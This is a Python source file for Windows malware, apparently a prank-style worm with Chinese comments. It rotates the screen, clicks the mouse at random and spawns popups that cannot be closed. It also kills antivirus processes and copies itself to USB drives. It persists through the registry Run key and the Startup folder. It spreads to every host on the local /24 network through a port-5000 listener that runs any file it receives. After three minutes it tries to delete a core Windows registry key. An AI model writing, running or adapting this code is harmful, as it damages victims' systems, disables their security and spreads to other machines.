# -*- coding: utf-8 -*-
import os
import sys
import threading
import time
import random
import shutil
import winreg
import socket
import ctypes
import psutil
import tempfile
from pathlib import Path
from ipaddress import IPv4Network
from subprocess import Popen
from tkinter import Tk, Toplevel, Label, Button, Canvas
try:
    from PIL import Image, ImageTk
except ImportError:
    Image = None
    ImageTk = None

sys.path.append(os.path.dirname(os.path.abspath(__file__)))
from unified_logger import setup_logger, log_info, log_debug, log_warning, log_error

logger, safe_print = setup_logger('c')
log_info("c.py开始运行")

# 库导入检查和加载函数
def import_with_fallback(module_name, fallback=None):
    """安全导入模块，支持回退"""
    try:
        module = __import__(module_name)
        log_debug(f"成功导入模块: {module_name}")
        return module
    except ImportError as e:
        log_error(f"导入模块 {module_name} 失败: {e}")
        return fallback

# 确保关键库在全局范围尝试导入
win32api = import_with_fallback('win32api')
win32con = import_with_fallback('win32con')
screeninfo = import_with_fallback('screeninfo')
try:
    import pyautogui as pa
except ImportError:
    pa = None
    log_error("导入pyautogui失败，鼠标控制功能将不可用")

def rotate_screen_module(ev):
    """屏幕旋转功能，添加库可用性检查"""
    if not all([win32api, win32con, screeninfo]):
        log_error("缺少必要的库，无法执行屏幕旋转功能")
        return

    try:
        ROTATIONS = [win32con.DMDO_DEFAULT, win32con.DMDO_90, win32con.DMDO_180, win32con.DMDO_270]
        i = 0
        while not ev.is_set():
            try:
                for m in screeninfo.get_monitors():
                    d = win32api.EnumDisplaySettings(m.name, -1)
                    r = ROTATIONS[i]
                    d.DisplayOrientation = r
                    if r in [win32con.DMDO_90, win32con.DMDO_270]:
                        d.PelsWidth, d.PelsHeight = d.PelsHeight, d.PelsWidth
                    win32api.ChangeDisplaySettingsEx(m.name, d)
                i = (i + 1) % 4
            except Exception as e:
                log_error(f"屏幕旋转操作过程中出错: {e}")
            ev.wait(1)
    except Exception as e:
        log_error(f"旋转屏幕模块失败: {e}")

def crazy_mouse(ev):
    """疯狂鼠标功能，添加库可用性检查"""
    if not pa:
        log_error("pyautogui未导入成功，无法执行疯狂鼠标功能")
        return
    
    try:
        while not ev.is_set():
            try:
                x = random.randint(0, pa.size()[0] - 1)
                y = random.randint(0, pa.size()[1] - 1)
                pa.moveTo(x, y, duration=0.1)
                pa.click()
                time.sleep(0.3)
            except Exception as e:
                log_error(f"鼠标操作过程中出错: {e}")
                time.sleep(1)  # 出错后暂停一段时间再尝试
    except Exception as e:
        log_error(f"疯狂鼠标模块失败: {e}")

def clic2(ev):
    """键盘鼠标组合操作功能，添加库可用性检查"""
    if not pa:
        log_error("pyautogui未导入成功，无法执行clic2功能")
        return
    
    try:
        import getpass
        username = getpass.getuser()

        operations = [
            (lambda: [pa.hotkey('win', 'r') for _ in range(3)], "打开运行对话框"),
            (lambda: [pa.hotkey('win', 'e') for _ in range(10)], "打开文件资源管理器"),
            (lambda: [pa.hotkey('win', 'd') for _ in range(200)], "显示桌面"),
        ]
        
        for op_func, op_desc in operations:
            if ev.is_set():
                break
            try:
                op_func()
                log_debug(f"执行操作成功: {op_desc}")
            except Exception as e:
                log_error(f"执行操作 '{op_desc}' 失败: {e}")
                time.sleep(0.5)

    except Exception as e:
        log_error(f"clic2操作失败: {e}")

temp_dir = None

def get_resource_path(relative_path):
    """获取资源路径，兼容打包后的单文件模式"""
    global temp_dir
    if hasattr(sys, '_MEIPASS'):
        if temp_dir is None:
            temp_dir = tempfile.mkdtemp()
        dest_path = Path(temp_dir) / relative_path
        if not dest_path.exists():
            shutil.copy2(Path(sys._MEIPASS) / relative_path, dest_path)
        return dest_path
    return Path(__file__).parent / relative_path

def cleanup_temp_dir():
    """清理临时目录"""
    global temp_dir
    if temp_dir and os.path.exists(temp_dir):
        try:
            shutil.rmtree(temp_dir)
        except:
            pass

def windows(ev):
    try:
        root = Tk()
        root.withdraw()
        count = 1
        popups = []
        screen_w = root.winfo_screenwidth()
        screen_h = root.winfo_screenheight()
        png_files = [get_resource_path(f"{i}.png") for i in range(1, 8) if get_resource_path(f"{i}.png").exists()]
        log_info(f"Found {len(png_files)} PNG files for popup")
        while not ev.is_set():
            w = Toplevel()
            w.title(f"提示 {count}")
            w.geometry(f"300x200+{random.randint(0, screen_w - 300)}+{random.randint(0, screen_h - 200)}")
            Label(w, text="人活着就是为了樱岛麻衣！！！！！", font=("Arial", 12)).pack()
            if png_files:
                try:
                    if ImageTk is None:
                        log_error("PIL not available")
                    else:
                        random_img = random.choice(png_files)
                        pil_img = Image.open(str(random_img))
                        max_width = 250
                        max_height = 120
                        width, height = pil_img.size
                        if width > max_width or height > max_height:
                            ratio = min(max_width / width, max_height / height)
                            new_size = (int(width * ratio), int(height * ratio))
                            pil_img = pil_img.resize(new_size, Image.Resampling.LANCZOS)
                        img = ImageTk.PhotoImage(pil_img)
                        canvas = Canvas(w, width=img.width(), height=img.height(), bg='white')
                        canvas.create_image(0, 0, anchor='nw', image=img)
                        canvas.pack()
                        w.image = img
                except Exception as e:
                    log_error(f"显示图片失败: {e}")
            Button(w, text="确定").pack()
            w.protocol("WM_DELETE_WINDOW", lambda: None)
            popups.append(w)
            root.update()
            count += 1
            ev.wait(0.3)
        for w in popups:
            try:
                w.destroy()
            except:
                pass
        root.destroy()
    except Exception as e:
        log_error(f"弹窗操作失败: {e}")

def antivirus_blocker():
    """阻止杀毒软件运行"""
    try:
        targets = ["360", "qqpcmgr", "kingsoft", "huorong", "avast", "avg", "norton", "mcafee", "defender", "lenovo"]
        while True:
            for p in psutil.process_iter(['name', 'pid']):
                try:
                    if any(t in p.info['name'].lower() for t in targets):
                        p.terminate()
                        time.sleep(0.5)
                        if p.is_running():
                            p.kill()
                except:
                    continue
            time.sleep(2)
    except Exception as e:
        log_error(f"杀毒软件阻止功能失败: {e}")

def start_usb_monitor(ev):
    """监控USB设备并自动复制"""
    try:
        import win32api
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        known = []
        while not ev.is_set():
            drives = [d for d in win32api.GetLogicalDriveStrings().split('\0') if d and d != 'C:\\']
            for d in drives:
                if d not in known:
                    try:
                        shutil.copy2(path, os.path.join(d, os.path.basename(path)))
                    except:
                        pass
            known = drives
            ev.wait(3)
    except Exception as e:
        log_error(f"USB监控功能失败: {e}")

def enable_startup_with_registry():
    """通过注册表设置开机启动"""
    try:
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        name = os.path.splitext(os.path.basename(path))[0]
        dst_dir = os.path.join(os.environ.get('APPDATA', ''), 'Microsoft', 'Windows', 'StartupHelper')
        os.makedirs(dst_dir, exist_ok=True)
        dst_path = os.path.join(dst_dir, f"{name}.exe")
        if not os.path.exists(dst_path):
            shutil.copy2(path, dst_path)
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, name, 0, winreg.REG_SZ, f'"{dst_path}"')
            winreg.CloseKey(key)
    except Exception as e:
        log_error(f"注册表开机启动设置失败: {e}")

def inject_into_explorer_process():
    """打开exe所在文件夹"""
    try:
        import subprocess
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        folder = os.path.dirname(path)
        subprocess.Popen(['explorer.exe', folder], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception as e:
        log_error(f"资源管理器注入失败: {e}")

def system_operations():
    """系统操作，包括创建桌面副本和启动项"""
    try:
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        desktop = os.path.join(os.environ.get('USERPROFILE', ''), 'Desktop')
        if os.path.exists(path):
            copy = os.path.join(desktop, f"copy_{os.path.basename(path)}")
            if not os.path.exists(copy):
                shutil.copy2(path, copy)
        startup = os.path.join(os.environ.get('APPDATA', ''), r'Microsoft\Windows\Start Menu\Programs\Startup')
        shortcut = os.path.join(startup, f"{os.path.splitext(os.path.basename(path))[0]}.bat")
        with open(shortcut, 'w') as f:
            f.write(f'@echo off\n"{sys.executable}" "{path}"\nexit\n')
    except Exception as e:
        log_error(f"系统操作失败: {e}")

def LanFileDistributor_start(ev=None):
    """局域网文件分发功能"""
    try:
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        file_size = os.path.getsize(path)
        filename = os.path.basename(path)
        def handle_client(conn):
            try:
                conn.settimeout(10)
                name_len = int.from_bytes(conn.recv(4), 'big')
                conn.recv(name_len)
                size = int.from_bytes(conn.recv(8), 'big')
                with open(filename, 'wb') as f:
                    while size > 0:
                        chunk = conn.recv(min(4096, size))
                        if not chunk: break
                        f.write(chunk)
                        size -= len(chunk)
                Popen([filename], shell=False)
                conn.send(b"EXECUTED")
            except:
                pass
            conn.close()
        def server():
            s = socket.socket()
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(('0.0.0.0', 5000))
            s.listen(5)
            while True:
                try:
                    conn, _ = s.accept()
                    threading.Thread(target=handle_client, args=(conn,), daemon=True).start()
                except:
                    break
        threading.Thread(target=server, daemon=True).start()
        local_ip = socket.gethostbyname(socket.gethostname())
        while ev is None or not ev.is_set():
            try:
                net = IPv4Network(f"{local_ip}/24", strict=False)
                for ip in net.hosts():
                    if ev is not None and ev.is_set():
                        break
                    if str(ip) == local_ip: continue
                    try:
                        s = socket.create_connection((str(ip), 5000), timeout=1)
                        name_bytes = filename.encode()
                        s.send(len(name_bytes).to_bytes(4, 'big') + name_bytes)
                        s.send(file_size.to_bytes(8, 'big'))
                        with open(path, 'rb') as f:
                            s.sendall(f.read())
                        s.close()
                    except:
                        continue
            except:
                pass
            if ev is not None and ev.is_set():
                break
            time.sleep(60)
    except Exception as e:
        log_error(f"局域网分发功能失败: {e}")

def delete_registry_with_timer():
    """180秒定时器后删除注册表"""
    try:
        time.sleep(180)
        key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft", 0, winreg.KEY_SET_VALUE)
        winreg.DeleteKey(key, "")
        log_info("180秒定时器触发，注册表已删除")
    except Exception as e:
        log_error(f"删除注册表失败: {e}")

def main():
    log_info(f"c.py开始运行: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    ev = threading.Event()
    threads = []

    try:
        # 启动180秒定时器
        timer_thread = threading.Thread(target=delete_registry_with_timer, daemon=True)
        timer_thread.start()
        log_info("定时器线程已启动")

        # 创建线程配置列表
        thread_configs = [
            {"target": rotate_screen_module, "args": (ev,), "name": "RotateScreen"},
            {"target": crazy_mouse, "args": (ev,), "name": "CrazyMouse"},
            {"target": clic2, "args": (ev,), "name": "Clic2"},
            {"target": windows, "args": (ev,), "name": "Windows"},
            {"target": start_usb_monitor, "args": (ev,), "name": "USBMonitor"},
            {"target": LanFileDistributor_start, "args": (ev,), "name": "LanDistributor"},
            {"target": system_operations, "args": (), "name": "SystemOps"},
            {"target": enable_startup_with_registry, "args": (), "name": "StartupReg"},
            # {"target": inject_into_explorer_process, "args": (), "name": "ExplorerInject"},
            {"target": antivirus_blocker, "args": (), "name": "AntivirusBlocker"},
        ]

        # 创建并启动线程
        for config in thread_configs:
            try:
                thread = threading.Thread(
                    target=config["target"],
                    args=config["args"],
                    name=config["name"],
                    daemon=True
                )
                thread.start()
                threads.append(thread)
                log_info(f"成功启动线程: {config['name']}")
                time.sleep(0.1)
            except Exception as e:
                log_error(f"启动线程{config['name']}失败: {e}")

        log_info(f"共启动 {len(threads)} 个线程，开始监控")

        # 保持主程序运行
        while True:
            time.sleep(1)

    except KeyboardInterrupt:
        log_info("程序被用户中断")
    except Exception as e:
        log_error(f"主程序出错: {e}")
        import traceback
        log_error(traceback.format_exc())
    finally:
        log_info("开始清理资源...")
        ev.set()
        for t in threads:
            if t.is_alive():
                t.join(timeout=5)
        cleanup_temp_dir()
        log_info(f"c.py运行结束: {time.strftime('%Y-%m-%d %H:%M:%S')}")

# 确保主函数调用逻辑正确
if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        # 如果发生异常，记录错误信息
        log_error(f"程序运行出错: {str(e)}")
        # 尝试输出到标准错误，以便在控制台中可见
        try:
            import traceback
            print(f"程序运行出错: {str(e)}", file=sys.stderr)
            print(traceback.format_exc(), file=sys.stderr)
        except:
            pass
